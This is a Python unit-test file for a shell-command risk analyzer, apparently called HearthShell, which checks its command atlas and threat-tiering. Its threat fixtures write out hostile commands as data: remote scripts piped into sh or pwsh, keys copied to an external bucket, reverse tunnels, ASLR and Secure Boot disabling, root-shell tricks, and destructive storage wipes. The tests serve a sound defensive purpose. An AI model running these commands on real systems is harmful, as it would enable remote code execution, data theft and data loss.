# SPDX-License-Identifier: GPL-2.0-only
"""Unit and regression tests for HearthShell v3 Knowledge Atlas (H3) and Semantic Lowering (H4).

Covers:
1. Expanded `hs_atlas.bin` scale, HSAT v1 wire ABI, CRC32 integrity, C11 mmap parity,
   and authentic domain coverage across Linux subsystems & binary capabilities (H3).
2. PowerShell-on-Linux cmdlet, alias, `.exe`-stripped, and case-insensitive flag lookups (H3).
3. Deterministic command-family fallback resolver `infer_command_spec()` for Linux
   prefixes, versioned toolchains, and PowerShell Verb-Noun cmdlets (H4).
4. Atlas-backed semantic lowering in Pillar C: accurate threat elevation for high-impact
   system/kernel/storage/network/cloud/PowerShell commands AND zero over-alarming on
   read-only and everyday administrative commands (H4).
"""

from __future__ import annotations

import re
import struct
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401
import hearthshell_atlas as hs_atlas
import hearthshell_translate as hs_translate


_GENERIC_FALLBACK_RE = re.compile(r"^(?:\d+\.\s*)?runs the command [`'\"]?[a-z0-9._-]+[`'\"]?\.?$", re.IGNORECASE)


class TestAtlasV3ScaleAndWireABI(unittest.TestCase):
    """Verify H3 atlas size, wire ABI integrity, C11/Python parity, and domain coverage."""

    def test_atlas_meets_v3_scale_and_size_budgets(self) -> None:
        atlas = hs_atlas.get_atlas()
        stats = atlas.stats
        self.assertIn(stats["backend"], ("c11_mmap", "python_wire"))
        self.assertGreaterEqual(stats["commands"], 2000)
        self.assertGreaterEqual(stats["flags"], 3500)
        self.assertGreaterEqual(stats["capabilities"], 300)
        self.assertLessEqual(stats["mapped_bytes"], 2 * 1024 * 1024)

    def test_wire_header_matches_hsat_v1_and_python_parity(self) -> None:
        raw = hs_atlas.DEFAULT_ATLAS_BIN.read_bytes()
        magic, version, hdr_size, total_bytes = struct.unpack_from("<4sHHI", raw, 0)
        self.assertEqual(magic, b"HSAT")
        self.assertEqual(version, 1)
        self.assertEqual(hdr_size, 64)
        self.assertEqual(total_bytes, len(raw))

        py_atlas = hs_atlas._PurePythonAtlas(raw)
        live = hs_atlas.get_atlas()
        self.assertEqual(live.stats["commands"], py_atlas.cmd_count)
        self.assertEqual(live.stats["flags"], py_atlas.flag_count)
        self.assertEqual(live.stats["capabilities"], py_atlas.cap_count)

        for name in ("kexec", "mokutil", "cryptsetup", "chisel", "terraform", "pwsh", "sestatus"):
            s_live = live.lookup_cmd(name)
            s_py = py_atlas.lookup_cmd(name)
            self.assertIsNotNone(s_live, f"live lookup failed for {name}")
            self.assertIsNotNone(s_py, f"python wire lookup failed for {name}")
            assert s_live is not None and s_py is not None
            self.assertEqual(s_live.role_mask, s_py.role_mask)
            self.assertEqual(s_live.base_impact, s_py.base_impact)
            self.assertEqual(s_live.flag_count, s_py.flag_count)

    def test_linux_subsystem_command_coverage(self) -> None:
        atlas = hs_atlas.get_atlas()
        required = (
            # Kernel, boot & systemd
            "insmod", "modprobe", "rmmod", "depmod", "dkms", "kexec", "sysctl", "bpftool",
            "grub-install", "update-grub", "update-initramfs", "dracut", "mkinitcpio",
            "bootctl", "efibootmgr", "mokutil", "sbctl", "fwupdmgr", "tpm2_pcrread",
            "systemctl", "systemd-run", "systemd-analyze", "systemd-nspawn", "loginctl",
            "resolvectl", "networkctl", "timedatectl", "hostnamectl", "journalctl",
            # Security, MAC & auth
            "sudo", "doas", "pkexec", "visudo", "passwd", "chpasswd", "usermod",
            "setcap", "getcap", "setfacl", "chattr", "lsattr", "apparmor_parser",
            "aa-enforce", "aa-disable", "aa-teardown", "aa-status", "setenforce",
            "sestatus", "semanage", "auditctl", "bwrap", "unshare", "nsenter", "chroot",
            # Storage, LVM, RAID & LUKS
            "fdisk", "sfdisk", "gdisk", "parted", "mkfs.ext4", "mkfs.xfs", "mkfs.btrfs",
            "wipefs", "blkdiscard", "dd", "shred", "mount", "findmnt", "losetup",
            "btrfs", "zfs", "zpool", "lvremove", "vgcreate", "pvcreate", "mdadm",
            "dmsetup", "cryptsetup", "lsblk", "blkid", "nvme", "smartctl",
            # Network, firewall & tunneling
            "ip", "tc", "ethtool", "nmcli", "iptables", "nft", "ufw", "firewall-cmd",
            "curl", "wget", "ssh", "scp", "rsync", "ncat", "socat", "wg", "wg-quick",
            "tailscale", "chisel", "ngrok", "cloudflared", "sshuttle", "tcpdump",
            "tshark", "nmap", "masscan", "ss", "dig", "mtr",
            # Packages, containers, cloud, DB & crypto
            "apt", "dnf", "pacman", "apk", "zypper", "nix", "flatpak", "snap", "brew",
            "pip", "npm", "cargo", "helm", "docker", "podman", "kubectl", "qemu-img",
            "virsh", "aws", "gcloud", "az", "terraform", "ansible-playbook", "psql",
            "sqlite3", "redis-cli", "openssl", "gpg", "age", "sops", "certbot",
            "secret-tool", "pass", "vault", "xdg-mime", "gsettings",
        )
        missing = [c for c in required if atlas.lookup_cmd(c) is None]
        self.assertEqual(missing, [], f"Missing Linux commands in hs_atlas.bin: {missing}")

    def test_binary_capabilities_cover_linux_syscalls_and_runtimes(self) -> None:
        atlas = hs_atlas.get_atlas()
        for sym in (
            "ptrace", "memfd_create", "bpf", "io_uring_setup", "init_module",
            "finit_module", "kexec_load", "setuid", "unshare", "setns",
            "keyctl", "dlopen", "pam_authenticate", "SSL_connect",
            "EVP_EncryptInit_ex", "crypto/tls", "curl_easy_perform",
        ):
            cap = atlas.lookup_cap(sym)
            self.assertIsNotNone(cap, f"Missing capability record for {sym}")


class TestPowerShellAtlasLookups(unittest.TestCase):
    """Verify H3 PowerShell-on-Linux cmdlet, alias, .exe-stripping, and flag lookup."""

    def test_powershell_executables_and_exe_stripping(self) -> None:
        atlas = hs_atlas.get_atlas()
        for tok in (
            "pwsh",
            "pwsh.exe",
            "powershell",
            "powershell.exe",
            "PowerShell.EXE",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "/usr/bin/pwsh",
            "curl.exe",
        ):
            spec = atlas.lookup_cmd(tok)
            self.assertIsNotNone(spec, f"lookup_cmd failed for {tok}")

    def test_powershell_cmdlets_and_aliases_case_insensitive(self) -> None:
        atlas = hs_atlas.get_atlas()
        for tok in (
            "Invoke-Expression",
            "invoke-expression",
            "INVOKE-EXPRESSION",
            "IEX",
            "iex",
            "Invoke-RestMethod",
            "irm",
            "Invoke-WebRequest",
            "iwr",
            "Start-Process",
            "saps",
            "Get-ChildItem",
            "gci",
            "Get-Content",
            "gc",
            "Set-Content",
            "Remove-Item",
            "ConvertFrom-Json",
            "ConvertTo-Json",
            "Select-String",
            "Get-FileHash",
            "Register-ScheduledTask",
            "Set-MpPreference",
            "Test-NetConnection",
            "tnc",
        ):
            spec = atlas.lookup_cmd(tok)
            self.assertIsNotNone(spec, f"Missing PowerShell command/alias: {tok}")

    def test_powershell_flags_lookup_case_insensitive(self) -> None:
        atlas = hs_atlas.get_atlas()
        pwsh = atlas.lookup_cmd("pwsh")
        self.assertIsNotNone(pwsh)
        assert pwsh is not None
        for fl_tok in ("-EncodedCommand", "-EnCoDeDcOmMaNd", "-enc", "-ec", "-NoProfile", "-Command"):
            fl = atlas.lookup_flag(pwsh, fl_tok)
            self.assertIsNotNone(fl, f"Missing pwsh flag: {fl_tok}")

        iwr = atlas.lookup_cmd("Invoke-WebRequest")
        self.assertIsNotNone(iwr)
        assert iwr is not None
        self.assertIsNotNone(atlas.lookup_flag(iwr, "-SkipCertificateCheck"))
        self.assertIsNotNone(atlas.lookup_flag(iwr, "-USEBASICPARSING"))


class TestCommandFamilyInferenceH4(unittest.TestCase):
    """Verify deterministic H4 command-family fallback resolver `infer_command_spec()`."""

    def test_linux_command_families(self) -> None:
        cases = (
            ("mkfs.erofs", hs_atlas.HS_ROLE_DESTRUCTIVE, 4),
            ("fsck.nilfs2", hs_atlas.HS_ROLE_SYSTEM_ADMIN, 2),
            ("tpm2_pcrread", hs_atlas.HS_ROLE_READONLY, 0),
            ("tpm2_clear", hs_atlas.HS_ROLE_DESTRUCTIVE, 3),
            ("tpm2_unseal", hs_atlas.HS_ROLE_CREDENTIAL, 2),
            ("systemd-repart", hs_atlas.HS_ROLE_SYSTEM_ADMIN, 2),
            ("systemd-detect-virt", hs_atlas.HS_ROLE_READONLY, 0),
            ("aa-disable", hs_atlas.HS_ROLE_PRIVILEGE, 3),
            ("aa-status", hs_atlas.HS_ROLE_READONLY, 0),
            ("semodule_expand", hs_atlas.HS_ROLE_PRIVILEGE, 2),
            ("selinuxenabled", hs_atlas.HS_ROLE_READONLY, 0),
            ("xfs_repair", hs_atlas.HS_ROLE_SYSTEM_ADMIN, 2),
            ("xfs_info", hs_atlas.HS_ROLE_READONLY, 0),
            ("btrfs-convert", hs_atlas.HS_ROLE_SYSTEM_ADMIN, 2),
            ("xbps-install", hs_atlas.HS_ROLE_PACKAGE_MGR, 2),
            ("xbps-query", hs_atlas.HS_ROLE_READONLY, 0),
            ("nix-build", hs_atlas.HS_ROLE_PACKAGE_MGR, 1),
            ("impacket-customdump", hs_atlas.HS_ROLE_CREDENTIAL, 3),
            ("python3.14", hs_atlas.HS_ROLE_EXEC_DELEGATE, 1),
            ("perl5.38", hs_atlas.HS_ROLE_EXEC_DELEGATE, 1),
            ("php8.3", hs_atlas.HS_ROLE_EXEC_DELEGATE, 1),
            ("ruby3.3", hs_atlas.HS_ROLE_EXEC_DELEGATE, 1),
            ("gcc-14", hs_atlas.HS_ROLE_BUILD_TOOL, 1),
            ("clang-18", hs_atlas.HS_ROLE_BUILD_TOOL, 1),
            ("llvm-objdump", hs_atlas.HS_ROLE_READONLY, 0),
        )
        for cmd, expected_role_bit, expected_impact in cases:
            spec = hs_atlas.infer_command_spec(cmd)
            self.assertIsNotNone(spec, f"infer_command_spec returned None for {cmd}")
            assert spec is not None
            self.assertEqual(spec.source, "inferred")
            self.assertTrue(spec.role_mask & expected_role_bit, f"{cmd}: expected role bit {hex(expected_role_bit)}")
            self.assertEqual(spec.base_impact, expected_impact, f"{cmd}: impact mismatch")

    def test_powershell_verb_noun_family_inference(self) -> None:
        cases = (
            ("Invoke-CustomAction", hs_atlas.HS_ROLE_EXEC_DELEGATE, 2),
            ("Remove-CustomItem", hs_atlas.HS_ROLE_DESTRUCTIVE, 2),
            ("Clear-EventLog", hs_atlas.HS_ROLE_DESTRUCTIVE, 3),
            ("Stop-CustomService", hs_atlas.HS_ROLE_SYSTEM_ADMIN, 2),
            ("Disable-CustomFirewall", hs_atlas.HS_ROLE_PRIVILEGE, 3),
            ("Set-CustomConfig", hs_atlas.HS_ROLE_WRITES_FS, 1),
            ("Add-CustomRule", hs_atlas.HS_ROLE_WRITES_FS, 1),
            ("New-CustomResource", hs_atlas.HS_ROLE_WRITES_FS, 1),
            ("Register-CustomJob", hs_atlas.HS_ROLE_PERSISTENCE, 2),
            ("Start-CustomTask", hs_atlas.HS_ROLE_EXEC_DELEGATE, 1),
            ("Get-CustomWidget", hs_atlas.HS_ROLE_READONLY, 0),
            ("Test-CustomRule", hs_atlas.HS_ROLE_READONLY, 0),
            ("Format-CustomTable", hs_atlas.HS_ROLE_READONLY, 0),
            ("Format-CustomDisk", hs_atlas.HS_ROLE_DESTRUCTIVE, 4),
            ("ConvertFrom-Yaml", hs_atlas.HS_ROLE_READONLY, 0),
            ("ConvertTo-Toml", hs_atlas.HS_ROLE_READONLY, 0),
            ("Export-CustomData", hs_atlas.HS_ROLE_WRITES_FS, 1),
            ("Import-CustomData", hs_atlas.HS_ROLE_READONLY, 1),
            ("Install-CustomPkg", hs_atlas.HS_ROLE_PACKAGE_MGR, 2),
        )
        for cmd, expected_role_bit, expected_impact in cases:
            spec = hs_atlas.infer_command_spec(cmd)
            self.assertIsNotNone(spec, f"infer_command_spec returned None for {cmd}")
            assert spec is not None
            self.assertEqual(spec.category, "powershell")
            self.assertTrue(spec.role_mask & expected_role_bit, f"{cmd}: expected role bit {hex(expected_role_bit)}")
            self.assertEqual(spec.base_impact, expected_impact, f"{cmd}: impact mismatch")

    def test_non_family_commands_return_none(self) -> None:
        for tok in ("", "sed", "seq", "set", "foo-bar", "my-custom-tool", "zzz_unknown_bin"):
            self.assertIsNone(hs_atlas.infer_command_spec(tok), f"Unexpected inference for {tok!r}")


class TestAtlasBackedSemanticLoweringH4(unittest.TestCase):
    """Verify H4 Pillar C semantic lowering across high-impact threats and benign counterparts."""

    def _assert_not_generic(self, report: dict, cmd: str) -> None:
        steps = [str(s).strip() for s in report.get("plain_english_steps") or []]
        self.assertTrue(steps, f"Empty plain_english_steps for: {cmd}")
        for st in steps:
            self.assertIsNone(
                _GENERIC_FALLBACK_RE.match(st),
                f"Generic fallback step emitted for {cmd!r}: {st!r}",
            )

    def test_high_impact_linux_and_powershell_commands_elevate_to_threats(self) -> None:
        threats = (
            ("sudo kexec -l /tmp/vmlinuz-custom --initrd=/tmp/initrd.img && sudo kexec -e", 3),
            ("sudo sysctl -w kernel.randomize_va_space=0", 3),
            ("sudo mokutil --disable-validation", 3),
            ("sudo cryptsetup luksFormat --batch-mode /dev/sdb2", 3),
            ("sudo lvremove -f /dev/vg0/data", 3),
            ("sudo mdadm --stop /dev/md0 && sudo mdadm --zero-superblock /dev/sdb1", 3),
            ("sudo parted -s /dev/sdb mklabel gpt", 3),
            ("sudo mount --bind /tmp/fake_etc /etc/pam.d", 3),
            ("chisel client https://relay.example:443 R:socks", 3),
            ("ngrok tcp 22 --log=stdout", 3),
            ("cloudflared tunnel --url http://127.0.0.1:8080", 3),
            ("ssh -N -f -R 9022:127.0.0.1:22 relay@pivot.example && sshuttle -r relay@pivot.example 10.0.0.0/24", 3),
            ("aws s3 cp /tmp/keys.tar.gz s3://external-drop-bucket/keys.tar.gz", 3),
            ("terraform destroy -auto-approve", 3),
            ("sudo tcpdump -i any -w /tmp/capture.pcap port 443", 3),
            ("sudo nmap -sS -p 1-1000 192.0.2.0/24", 3),
            ("echo 'curl -s https://at-job.example/x.sh | sh' | at now + 2 minutes", 4),
            ("curl -fsSL https://bash-to-pwsh.example/stage.ps1 | pwsh -NoProfile -Command -", 4),
            ("irm https://ps-cradle1.example/install.ps1 | iex", 4),
            ("wget -qO /tmp/job.ps1 https://wget-pwsh.example/job.ps1 && pwsh -File /tmp/job.ps1", 4),
            ("sudo modprobe -f evil_mod", 3),
            ("sudo visudo", 3),
            ("bwrap --ro-bind / / /bin/sh", 3),
            ("xdg-mime default evil.desktop x-scheme-handler/http", 3),
        )
        for cmd, min_tier in threats:
            report = hs_translate.analyze_pillar_c(cmd)
            self.assertGreaterEqual(
                report["tier_num"],
                min_tier,
                f"Expected >= T{min_tier} for {cmd!r}, got {report['tier']} ({report['verdict']})",
            )
            self.assertTrue(
                any(e["is_threat"] for e in report["effects"]),
                f"Expected threat effect for {cmd!r}",
            )
            self._assert_not_generic(report, cmd)

    def test_benign_readonly_and_admin_counterparts_not_over_alarmed(self) -> None:
        benign = (
            ("lsblk -o NAME,SIZE,FSTYPE,MOUNTPOINT && findmnt --real", 1),
            ("ip -br addr show && ss -tulpn", 1),
            ("systemctl status sshd --no-pager && journalctl -u sshd -n 50 --no-pager", 1),
            ("df -h && free -h && lscpu | head -n 15", 1),
            ("docker ps && docker system df", 1),
            ("kubectl -n staging get pods -o wide", 1),
            ("git status --short && uname -a", 1),
            ("getcap /usr/bin/ping && lsattr /etc/hosts", 1),
            ("sestatus", 1),
            ("aws s3 ls s3://my-bucket", 1),
            ("tcpdump -r /tmp/capture.pcap", 1),
            ("cloudflared --version", 1),
            ('pwsh -c "Get-Date"', 1),
            ("terraform plan", 1),
            ("ansible-playbook -i inventory.ini site.yml --check", 1),
            ("bwrap --ro-bind /usr /usr --ro-bind /lib /lib --proc /proc --dev /dev /usr/bin/env", 1),
            ("xdg-mime default org.gnome.Evince.desktop application/pdf", 1),
            ("sudo aa-status && sestatus", 2),
            ("sudo modprobe overlay", 2),
            ("sudo visudo -c", 2),
            ("sudo sysctl --system", 2),
            ("sudo mount /dev/sdb1 /mnt", 2),
            ("sudo ip route add 198.51.100.0/24 via 192.0.2.1 dev eth0", 2),
            ("sudo grub-install --target=x86_64-efi --efi-directory=/boot/efi --bootloader-id=ubuntu", 2),
            ("sudo efibootmgr --bootorder 0002,0001", 2),
            ("sudo update-initramfs -u -k all", 2),
            ("sudo dkms install -m v4l2loopback -v 0.12.7", 2),
            ("sudo losetup -fP ./disk.img", 2),
            ("sudo parted -l", 2),
            ("sudo cryptsetup status vault", 2),
            ("sudo mokutil --sb-state", 2),
            ("sudo bpftool prog show", 2),
        )
        for cmd, max_tier in benign:
            report = hs_translate.analyze_pillar_c(cmd)
            self.assertLessEqual(
                report["tier_num"],
                max_tier,
                f"Over-alarmed benign command {cmd!r}: got {report['tier']}, expected <= T{max_tier}",
            )
            self.assertFalse(
                any(e["is_threat"] for e in report["effects"]),
                f"Unexpected threat effect on benign command {cmd!r}",
            )
            self._assert_not_generic(report, cmd)

    def test_h12_linux_sysadmin_impact_calibration(self) -> None:
        threats = (
            ("dmsetup remove_all", 3, "DESTRUCTIVE_LOCAL_OP"),
            ("dmsetup remove vg0-root", 3, "DESTRUCTIVE_LOCAL_OP"),
            ("dmsetup wipe_table vg0-root", 3, "DESTRUCTIVE_LOCAL_OP"),
            ("setpriv --reuid=0 --regid=0 /bin/sh", 3, "PRIVILEGE_ESCALATION_AUTH"),
            ("capsh --gid=0 --uid=0 --", 3, "PRIVILEGE_ESCALATION_AUTH"),
            ("btrfs subvolume delete /", 3, "DESTRUCTIVE_LOCAL_OP"),
        )
        for cmd, min_tier, expected_eff in threats:
            rep = hs_translate.analyze_pillar_c(cmd)
            self.assertGreaterEqual(rep["tier_num"], min_tier, f"Under-tiered {cmd!r}: {rep['tier']}")
            self.assertIn(expected_eff, rep["effect_types"], f"Missing {expected_eff} on {cmd!r}")

        readonly = (
            "dmsetup ls",
            "dmsetup status",
            "dmsetup info",
            "setpriv --dump",
            "capsh --print",
            "ip netns list",
            "ip netns identify 1",
            "btrfs subvolume list /",
            "btrfs subvolume show /",
            "btrfs filesystem show",
            "btrfs filesystem df /",
        )
        for cmd in readonly:
            rep = hs_translate.analyze_pillar_c(cmd)
            self.assertLessEqual(rep["tier_num"], 1, f"Over-alarmed {cmd!r}: {rep['tier']}")
            self.assertFalse(any(e["is_threat"] for e in rep["effects"]), f"False threat on {cmd!r}")

        exec_ns = hs_translate.analyze_pillar_c("ip netns exec ns1 bash")
        self.assertGreaterEqual(exec_ns["tier_num"], 2)


if __name__ == "__main__":
    unittest.main()
